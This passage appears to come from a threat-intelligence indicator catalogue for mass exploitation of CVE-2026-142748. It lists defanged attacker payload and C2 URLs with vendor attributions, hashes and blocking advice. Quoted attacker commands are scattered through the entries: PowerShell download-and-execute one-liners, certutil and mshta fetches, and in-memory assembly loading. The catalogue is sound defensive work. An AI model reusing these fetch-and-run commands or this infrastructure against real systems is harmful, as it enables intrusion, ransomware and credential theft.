- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: download_url; first-hand, confidence medium; Unit 42 (honeypot: its unpatched Exchange server, network capture): IOC table says referenced in exploit requests. The injected code reads this payload URL from a custom request header and downloads it; `data.js` is a .NET assembly served as JavaScript that carries the encrypted encryptor and the MSBuild project template. Vendor spelling `hxxp://198.211.104[.]54/data[.]js`.; first seen 2026-12-12; last seen 2026-12-13; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: download_url; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): payload URL carried in a random `X-` request header in 9 runs of the loader kit (6 from 198.211.104[.]54, 3 from 168.144.137[.]247), 2026-12-11T22:18Z to 2026-12-13T10:49Z. The injected VB downloads it with `WebClient().DownloadData` and runs it in memory with `Assembly.Load(bytes).CreateInstance("D")`; going by the code, Lupovis says it is a .NET assembly exposing a class named `D`, and the `.js` name is a disguise. Vendor spelling hxxp://198.211.104[.]54/data.js.; first seen 2026-12-11T22:18Z; last seen 2026-12-13T10:49Z
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: download_url; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: the server fetched this URL at 04:30 UTC on 2026-12-12 after the exploit request; two `MSBuild.exe` processes then started as SYSTEM and Sorry ransomware encrypted files.; first seen 2026-12-12T04:30Z; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `hxxp://2.57.122[.]129:9099/inst<digits>.hta`

type: url · clusters: [C-13](clusters/C-13-wx-hta-miner.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "HTA dropper"): run as `mshta hxxp://2.57.122[.]129:9099/inst<digits>.hta` by the wx operator, active from 11:20 UTC on 2026-12-10 (Acronis clustering confidence: high; ours: medium); it writes a batch supervisor that relaunches XMRig every 20 seconds. Sophos's bulk IOC list has the same URL pattern.; first seen 2026-12-10T11:20Z

### `hxxp://208.123.119[.]125:54346/sspicli.dll`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `sspicli.dll` (SHA-1 `b904104a…`); two IP addresses and two domains are listed as "found in" it (Sophos does not say by whom). Hosting not stated.

### `hxxp://3024601841:1999/c`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry): script that `cmd.exe /c start /b powershell -c "iWR -USEb ...|ieX"` downloads and runs in memory, using abbreviated mixed-case aliases; 3024601841 is the decimal form of 180.71.194[.]241.

### `hxxp://38.242.137[.]130:7000/get/J4I2BWp1pD/netsrv.exe`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "payload, saved as C:\ProgramData\netsvc\netsvc.exe (not identified)"): the `netsrv.exe` payload that `b.bat`, fetched from 180.71.194[.]241, downloads.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `netsrv.exe` (SHA-256 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa); Huntress says the batch script `f` installs the `netsrv` miner.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): Huntress lists this URL serving the `netsrv` miner (C-06).

### `hxxp://38.33.137[.]165:30858/Wmdrb`

type: url · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Rapid7 (telemetry from impacted customers, "some environments"; Rapid7 acquired and analysed the scripts and beacon): script that PowerShell `(IEX ((new-object net.webclient).downloadstring(...)))` fetched and ran; an obfuscated loader that runs a second-stage PowerShell shellcode runner in memory, which injects a Cobalt Strike beacon. Rapid7 writes the scheme `hxxp[://]` and leaves the address undefanged.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "Cobalt Strike loader"): on 2026-12-09, mostly against North American servers, an obfuscated PowerShell loader whose encoded command decodes to the comment `<# Validate cluster node certificate chain #>` and a character array offset by 172 fetched this URL, in some cases through `SQLPS.exe` (the SQL Server PowerShell host); only a few servers produced live beacons from `powershell.exe`, all between 12:18 and 16:01 UTC on 2026-12-09. Acronis credits Rapid7 with identifying the payload as a Cobalt Strike 4.4 loader.; first seen 2026-12-09
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): the C-09 Cobalt Strike loader URL that Rapid7 published on 2026-12-09. Listed beside the copied Rapid7 addresses; whether Sophos saw it in its own telemetry is unknown (our reading: possibly copied from Rapid7, so not counted as independent).; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `hxxp://38.55.133[.]238:32002/api/installer/download?sheetId=DBJB5cm1gaY&platform=win32&kind=ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `install-agent.ps1` (SHA-1 `4695bf3a…`), per that hash's note, which truncates the URL after `download`. Hosting not stated.

### `hxxp://45.248.9[.]172:8518/image/tools/cve.exe`

type: url

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry): file `certutil.exe -urlcache -split -f` tried to save as `C:\Windows\Temp\svc.exe` and run in the same command (attempted, blocked).
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): no note. The `cve.exe` that Field Effect saw `certutil` try to download on one server; Sophos also lists `cve.exe` on 155.117.98[.]101:2234 (bulk list). Hosting not stated.

### `hxxp://45.39.198[.]18/install.ps1`

type: url · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC CSV, no description; the report (victim telemetry) says the loader `install.ps1` was retrieved from 45.39.198[.]18.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): the `install.ps1` loader that Huntress reports from this host.

### `hxxp://45.86.68[.]64/1.ps1`

type: url · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry, 2026-12-10, multiple organisations): script that decoded PowerShell `[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; IEX(New-Object Net.WebClient).DownloadString(...)` runs in memory; Field Effect says the TLS 1.2 setting does nothing for plain HTTP, suggesting a generic loader template, and that the content is recoverable only from script block logging, AMSI or network capture.; first seen 2026-12-10
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): script; the CSV lists its SHA-1 (`2dcf95bc…`) and a Python second stage it fetched. Field Effect saw this URL in the `NEMESIIS-END` wrapper.

### `hxxp://59.96.60[.]100:6767/f`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served the batch script `f` (SHA-256 3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb).
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): no description; Huntress lists this URL serving the C-06 miner batch script `f`.

### `hxxp://64.120.92[.]37/py2bd/c2py-v5.22.zip`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): package that `install_user.ps1` (`0b497049…`) downloads and installs (SHA-1 `fd9d2cff…`). The note defangs it as `http[:]//`. Hosting not stated.

### `hxxp://64.120.92[.]37/py2bd/install_user.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `install_user.ps1` (SHA-1 `0b497049…`), which downloads and installs two Python packages. Hosting not stated.

### `hxxp://64.83.17[.]253:8000/nx.aspx`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `nx.aspx` (SHA-1 `8458f875…`). Hosting not stated.

### `hxxp://64.83.17[.]253:8000/t1/d.bin`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `d.bin` (SHA-1 `53529c98…`), decoded by `l.ps1`. Hosting not stated.

### `hxxp://64.83.17[.]253:8000/t1/l.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `l.ps1` (SHA-1 `5abb22ba…`), which decodes `d.bin` from the same server. Hosting not stated.

### `hxxp://64.83.17[.]253:8080/updates/check`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `url` in the JSON configuration embedded in the decrypted PowerShell from `d.bin` (our reading: its C2 check-in URL). The note defangs it as `http[:]//`. Hosting not stated.

### `hxxp://70.34.206[.]199:8000/w.aspx`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `w.aspx` (SHA-1 `2fdcba80…`). Hosting not stated.

### `hxxp://84.32.70[.]155:23457/rs_32efff721d97.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `rs_32efff721d97.exe` (SHA-1 `2890493c…`). Hosting not stated.

### `hxxp://84.32.70[.]155:23457/rs_pool_000.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served a reverse SOCKS proxy (SHA-1 `73604c6d…`). Hosting not stated.

### `hxxp://888317[.]xyz`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: c2; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (no note): the TDGate C2 domain that Field Effect found in `nw.exe` (C-05), listed as a bare URL.

### `hxxp://91.213.189[.]7:8899/GodPotato-NET4.exe`

type: url · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: download_url; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): staging URL, public GodPotato privilege-escalation tool fetched by victims during the privilege-escalation passes (SYSTEM recorded on one server).; first seen 2026-12-11T21:33Z; last seen 2026-12-11T22:19Z

### `hxxp://91.213.189[.]7:8899/PrintSpoofer64.exe`

type: url · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: download_url; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): staging URL, public PrintSpoofer privilege-escalation tool fetched by victims during the privilege-escalation passes.; first seen 2026-12-11T21:33Z; last seen 2026-12-11T22:19Z

### `hxxp://91.213.189[.]7:8899/SvcTelemetry.dll`

type: url · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: download_url; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): staging URL, the DLL beacon, which the deployment tool downloads with `certutil` to `C:\Windows\Temp\SvcTelemetry.dll`; one folder records a day of delivery attempts against one server.; first seen 2026-12-12T00:22Z; last seen 2026-12-12T16:14Z

### `hxxp://91.213.189[.]7:8899/egress_test.txt`

type: url · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: download_url; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): staging URL, test file victims fetch to check that they can reach out at all.; first seen 2026-12-11T21:33Z; last seen 2026-12-11T22:19Z

### `hxxp://91.213.189[.]7:8899/stats.aspx`

type: url · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: download_url; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): staging URL, listed among the staging URLs; Lupovis does not say what it is or whether it was used.

### `hxxp://95.179.136[.]140:8080/sv1.dat`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `sv1.dat` (SHA-1 `8a8ae6bc…`). Hosting not stated.

### `hxxp://www[.]intranetntplc[.]com/meshagents?id=4&meshid=m3FH5eGx7ELM%40KuUhOmVRKMsXP8df3O6ERszIj77B%40ibk0fKsaIV2oae1VTh4zJE&installflags=0`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served a mesh agent (SHA-1 `f335557e…`). Our note: `/meshagents` with a `meshid` is the agent download of a MeshCentral remote-management server, so this host very likely runs the attacker's MeshCentral; Sophos lists the URL both percent-encoded and over HTTP. Whether the domain is attacker-registered is not stated.

### `hxxps://167-114-187-145[.]sslip[.]io/wd.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `wd.ps1` (SHA-1 `5e12b91d…`). An sslip[.]io wildcard-DNS name for 167.114.187[.]145 (our note): block the full hostname or URL, not `sslip[.]io`.

### `hxxps://169.254.169[.]254/metadata`

type: url · ⚠ Do not block

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: target; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "Referenced by nj8ao4.ps1" (downloaded from Catbox). The link-local cloud instance-metadata endpoint (our note): a script that queries it from an IIS server is looking for cloud credentials. Legitimate on its own.

### `hxxps://179[.]43[.]175[.]22[.]nip[.]io/dl/avkiller_2d.zip`

type: url · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "side-load package"): the WinWatchdog PowerShell installer, delivered through the exploit, downloads this archive into `%TEMP%\W<digits>\` and runs the `zoom.exe` inside it. The host is a nip[.]io wildcard-DNS name for 179.43.175[.]22 (our note): block the full URL, not `nip[.]io`.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): archive the script downloads, extracts to a random `W<digits>` folder under the temporary directory and runs `zoom.exe` from in a hidden window; Field Effect says the name suggests a tool that disables antivirus and EDR software.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): note "From telemetry": the archive of Field Effect's Variant E (one server) (SHA-1 `543be03d…`), whose `winmm.dll` is side-loaded by `zoom.exe`.

### `hxxps://179[.]43[.]175[.]22[.]nip[.]io/dl/v8agent.exe`

type: url · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "implant, saved as C:\ProgramData\winsvc.exe"): the WinWatchdog installer fetches the implant `v8agent.exe` from here and saves it as `C:\ProgramData\winsvc.exe`; the `WinWatchdog` task re-downloads it every five minutes if it has been quarantined.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): payload the script downloads 60 seconds after starting `zoom.exe`, saves as `C:\ProgramData\winsvc.exe` and runs.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `v8agent.exe` (SHA-1 `a6fb3861…`, "Seen in telemetry as v8agent.exe"), the payload of Field Effect's Variant E (one server).

### `hxxps://179.43.175[.]22/dl/credscan6.ps1`

type: url · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (partner's IIS logs and endpoint telemetry of one domain controller, 2026-12-10; IOC table "credential-scanning script"): script the WinWatchdog installer tried to download; Acronis does not say whether the download succeeded. On the bare address of the WinWatchdog download and C2 server.

### `hxxps://45-207-225-224[.]sslip[.]io:7443/dl/fd865e6bc841d84437b1/FujimiHelper.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `FujimiHelper.exe` (SHA-1 `af6d4b32…`). An sslip[.]io wildcard-DNS name for 45.207.225[.]224 (our note): block the full hostname or URL, not `sslip[.]io`.

### `hxxps://cloud[.]hello-guitar[.]com/apps/richdocumentscode/dlllhost.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `dlllhost.exe` (SHA-1 `44de0cf8…`), a misspelling of `dllhost.exe`. The path is a Nextcloud app folder (our note: possibly a compromised Nextcloud server); block the full URL.

### `hxxps://filebin[.]net/nemesiis2026`

type: url · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): the Filebin folder that Field Effect saw serving per-server scripts in the `NEMESIIS-END` wrapper. Filebin is a public file-sharing service; the folder name is attacker-chosen: block the full URL, not `filebin[.]net`.; VARIANT: `hxxps://filebin[.]net/nemesiis2026/`, Acronis, trailing slash only

### `hxxps://filebin[.]net/nemesiis2026/`

type: url · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "delivery bin"): the public Filebin folder an infostealer operator downloaded PowerShell scripts from, from about 22:50 UTC on 2026-12-09, eighteen file names from `p-01` to `x-51`. Sophos lists the same folder without the trailing slash. An attacker-named folder on a shared platform: block the folder URL, not `filebin[.]net`.; first seen 2026-12-09; VARIANT: `hxxps://filebin[.]net/nemesiis2026`, Sophos, trailing slash only

### `hxxps://filebin[.]net/nemesiis2026/<any>-<digits>.ps1`

type: url · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), note "From Sophos telemetry (different values of x)": scripts in the attacker-named Filebin folder of C-14. Vendor spelling `<x>-NN.ps1`; whether `NN` is always two digits is not stated.; VARIANT: `hxxps://filebin[.]net/nemesiis2026/<any>.ps1?download=1` (Field Effect; the same folder spelled at different precision, our reading)

### `hxxps://filebin[.]net/nemesiis2026/<any>.ps1?download=1`

type: url · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry): infostealer scripts downloaded with the user agent `curl/8.5.0`, saved as `C:\Windows\Temp\p.ps1` and run hidden; vendor spelling `<name>.ps1`, eighteen names from `p-01` to `x-51`.; first seen 2026-12-09; VARIANT: `hxxps://filebin[.]net/nemesiis2026/<any>-<digits>.ps1` (Sophos; the same folder spelled at different precision, our reading)
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry): script fetched from the public file-sharing service Filebin, in a folder named for the vulnerability, with `iwr -UserAgent 'curl/8.5.0'`, saved to `C:\Windows\Temp\p.ps1` and run hidden, inside the `NEMESIIS-END` output format; the script name differed on each server and the folder was emptied within hours. Vendor spelling `<name>.ps1`. An attacker-chosen folder on a shared platform: block the folder path, not `filebin[.]net`.; VARIANT: `hxxps://filebin[.]net/nemesiis2026/<any>-<digits>.ps1` (Sophos; the same folder spelled at different precision, our reading)

### `hxxps://files[.]catbox[.]moe/0zkly4.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `0zkly4.ps1` (SHA-1 `795fd9a0…`). Catbox is a public file host: block the full URL.

### `hxxps://files[.]catbox[.]moe/nj8ao4.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `nj8ao4.ps1` (SHA-1 `1da69057…`), which references the cloud instance-metadata URL hxxps://169.254.169[.]254/metadata. Catbox is a public file host: block the full URL.

### `hxxps://github[.]com/hackerschoice/binary/raw/refs/heads/main/gsocket/bin/gs-netcat_x86_64-cygwin_full.zip`

type: url

